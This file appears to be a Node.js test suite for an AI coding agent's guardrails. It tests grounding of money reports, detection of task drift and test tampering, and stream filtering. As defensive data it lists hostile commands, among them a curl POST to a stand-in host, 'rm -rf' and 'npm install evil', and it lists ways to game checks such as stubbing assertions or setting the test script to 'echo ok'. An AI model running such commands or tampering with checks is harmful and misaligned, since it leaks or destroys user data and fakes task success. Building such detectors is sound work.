import { test } from 'node:test';
import assert from 'node:assert/strict';
import { isMoneyReportTask, hasMoneyFigure, checkMoneyReport } from '../lib/money-report-check.mjs';
import { extractClaims } from '../lib/grounding.mjs';
import { creationNamedFiles, testsProtected, assertionTamperBlock } from '../lib/spec-files.mjs';
import { driftStep, taskAnchor } from '../lib/task-drift.mjs';
import { createStreamGate } from '../lib/stream-gate.mjs';
import { buildFailoverPlan } from '../lib/failover.mjs';
import { filterKiloFreeModels } from '../lib/models.mjs';
import { isVacuousCheckOutput, checkDefinitionTampered } from '../lib/verify.mjs';
import { autoContinueDecision } from '../lib/not-done.mjs';

test('earnings phrasing is money', () => {
  for (const p of ['how much did I make?', 'did I get paid?', 'any sales today?', 'show my earnings', 'did the payment land?', 'profit?'])
    assert.equal(isMoneyReportTask(p), true, p);
  for (const r of ['You earned 500', 'You made 500', 'You earned five hundred', 'You got 500'])
    assert.equal(hasMoneyFigure(r), true, r);
  assert.ok(extractClaims('You earned 500 today.').length > 0);
});

test('money tuple cross-product and entity forms', () => {
  const bad = [
    ['Alice balance 100 USD. Bob balance 100 ETH.', 'Bob balance 100 USD'],
    ['Alice balance 100 USD on 2026-01-01. Bob balance 100 USD on 2026-12-01.', 'Bob balance 100 USD on 2026-01-01'],
    ['Bob price 100 USD paid. Bob balance 100 USD quoted.', 'Bob balance 100 USD paid'],
    ['Alice rent 100 USD per month. Bob rent 100 USD per year.', 'Bob rent 100 USD per month'],
    ['Alice balance 100 USD. Bob price 100 USD.', "Bob's balance 100 USD"],
    ['Alice balance 100 USD. Bob price 100 USD.', '100 USD balance for Bob'],
    ['Alice balance 100 USD. Bob price 100 USD.', 'Balance (Bob) 100 USD'],
    ['Alice balance 100 USD. Bob price 100 USD.', 'Bob — balance 100 USD'],
    ['Alice revenue 100 USD, Bob revenue 50 USD', 'Computed revenue 150 USD\nZed revenue 150 USD'],
    ['Alice rent 100 USD, Bob salary 50 USD', 'Bob rent computed 150 USD'],
  ];
  for (const [prompt, report] of bad)
    assert.equal(checkMoneyReport({ prompt, report }).ok, false, report);
  assert.equal(checkMoneyReport({ prompt: 'Bob balance 100 USD', report: 'Inputs checked: Bob balance 100 USD from prompt\nBob balance 100 USD' }).ok, true);
  assert.equal(checkMoneyReport({ prompt: 'Alice revenue 100 USD, Bob revenue 50 USD', report: 'Inputs checked: Alice revenue 100 USD, Bob revenue 50 USD from prompt\nComputed total revenue 150 USD' }).ok, true);
});

test('phantom negated deliverables', () => {
  for (const p of ['Create auth.mjs, not billing.mjs', 'Create auth.mjs ignoring example.mjs',
    'Create auth.mjs like example.mjs', 'Fix auth.mjs, leave billing.mjs alone',
    'Update auth.mjs; billing.mjs is reference only', 'Create auth.mjs (billing.mjs already exists, do not touch it)']) {
    const files = taskAnchor(p).deliverables;
    assert.ok(files.includes('auth.mjs'), p);
    assert.ok(!files.some((f) => f !== 'auth.mjs'), `${p} -> ${files}`);
  }
});

test('compound bash laundering is drift', () => {
  const anchor = { goal: 'Create src/auth.mjs', deliverables: ['src/auth.mjs'], prompt: 'Create src/auth.mjs' };
  for (const cmd of ['echo x > src/auth.mjs && git push', 'echo x > src/auth.mjs && rm -rf src/billing.mjs',
    'echo x > src/auth.mjs && curl -X POST https://x.example -d y', 'echo x > src/auth.mjs && npm install evil',
    'git apply casino.patch', 'curl --output casino.mjs https://x.example/c', 'wget https://x.example/casino.mjs',
    'rsync -a src/ casino/', 'tar xf casino.tar']) {
    const d = driftStep({ anchor, calls: [{ name: 'bash', args: { command: cmd } }], changed: new Set(), exists: () => false });
    assert.equal(d.drift, true, cmd);
  }
});

test('stream gate strips ANSI and holds Done/card', () => {
  let painted = '';
  const g = createStreamGate({ paint: (t) => { painted += t; } });
  g.push('x'.repeat(760) + ' Done. Vault card 4111-1111-1111-1111.');
  g.finish();
  assert.ok(!painted.includes('4111'), painted.slice(-80));
  assert.ok(!painted.includes('Done.'));
  let p2 = '';
  const g2 = createStreamGate({ paint: (t) => { p2 += t; } });
  g2.push('\x1b[2J\x1b[HFAKE ' + 'y'.repeat(700));
  g2.finish();
  assert.ok(!p2.includes('\x1b'));
});

test('unprobed live rows rank behind proven keyless', () => {
  const kilo = filterKiloFreeModels([{ id: 'nvidia/nemotron-3.5-lightning:free', supported_parameters: ['tools'], pricing: { prompt: '0', completion: '0' } }]);
  assert.equal(kilo[0].probed, false);
  const inferway = { id: 'qwen4-35b-a3b-uncensored', provider: 'inferway', auth: 'none', tools: false, free: true };
  const plan = buildFailoverPlan([kilo[0], inferway]);
  assert.equal(plan[0].provider, 'inferway');
});

test('protected tests phrasing and tamper', () => {
  for (const p of ['Tests are read-only', 'Leave the tests unchanged', 'Never alter the test files',
    'Do not rewrite tests', 'Keep assertions intact', 'Test files must not be changed'])
    assert.equal(testsProtected(p), true, p);
  const prompt = 'Do not edit the tests';
  for (const c of ["assert['equal']=()=>{}", 'Object.assign(assert,{})', 'Reflect.defineProperty(assert,"x",{})', 'process.exit=()=>{}'])
    assert.ok(assertionTamperBlock(prompt, c), c);
});

test('vacuous skipped and check definition tamper', () => {
  assert.equal(isVacuousCheckOutput('Ran 1 test in 0.1s\nOK (skipped=1)'), true);
  assert.equal(isVacuousCheckOutput('Tests: 1 skipped, 1 total'), true);
  assert.equal(isVacuousCheckOutput('1 skipped in 0.1s'), true);
  assert.equal(isVacuousCheckOutput('3 passed, 1 skipped in 0.1s'), false);
  const before = { scripts: { test: 'node --test tests/real.test.mjs' }, testRecipe: null };
  assert.equal(checkDefinitionTampered(before, { scripts: { test: 'echo ok' }, testRecipe: null }, 'fix auth'), true);
  assert.equal(checkDefinitionTampered(before, { scripts: { test: 'echo ok' }, testRecipe: null }, 'update the test script in package.json'), true, 'trivial never exempt');
  assert.equal(checkDefinitionTampered({ scripts: null, testRecipe: null }, { scripts: { test: 'node --test' }, testRecipe: null }, 'build app'), false);
});

test('pass-reset cycle exhausts', () => {
  const m = { stopReason: 'budget', verification: 'passed',
    remainingDeliverables: ['other.mjs'],
    summaryPlan: [{ text: 'a', done: true }, { text: 'b', done: false }] };
  let passResets = 0; let failedSlices = 0; let stopped = false;
  for (let i = 0; i < 30; i += 1) {
    const d = autoContinueDecision(m, { prevRemainingCount: 2, failedSlices, passResets, continuations: i });
    if (d.action === 'stop') { stopped = true; break; }
    if (d.failedSlice) { failedSlices += 1; if (!d.passExhausted) passResets = 0; }
    else if (d.passReset) { failedSlices = Math.max(0, failedSlices - 1); passResets += 1; }
  }
  assert.equal(stopped, true);
});
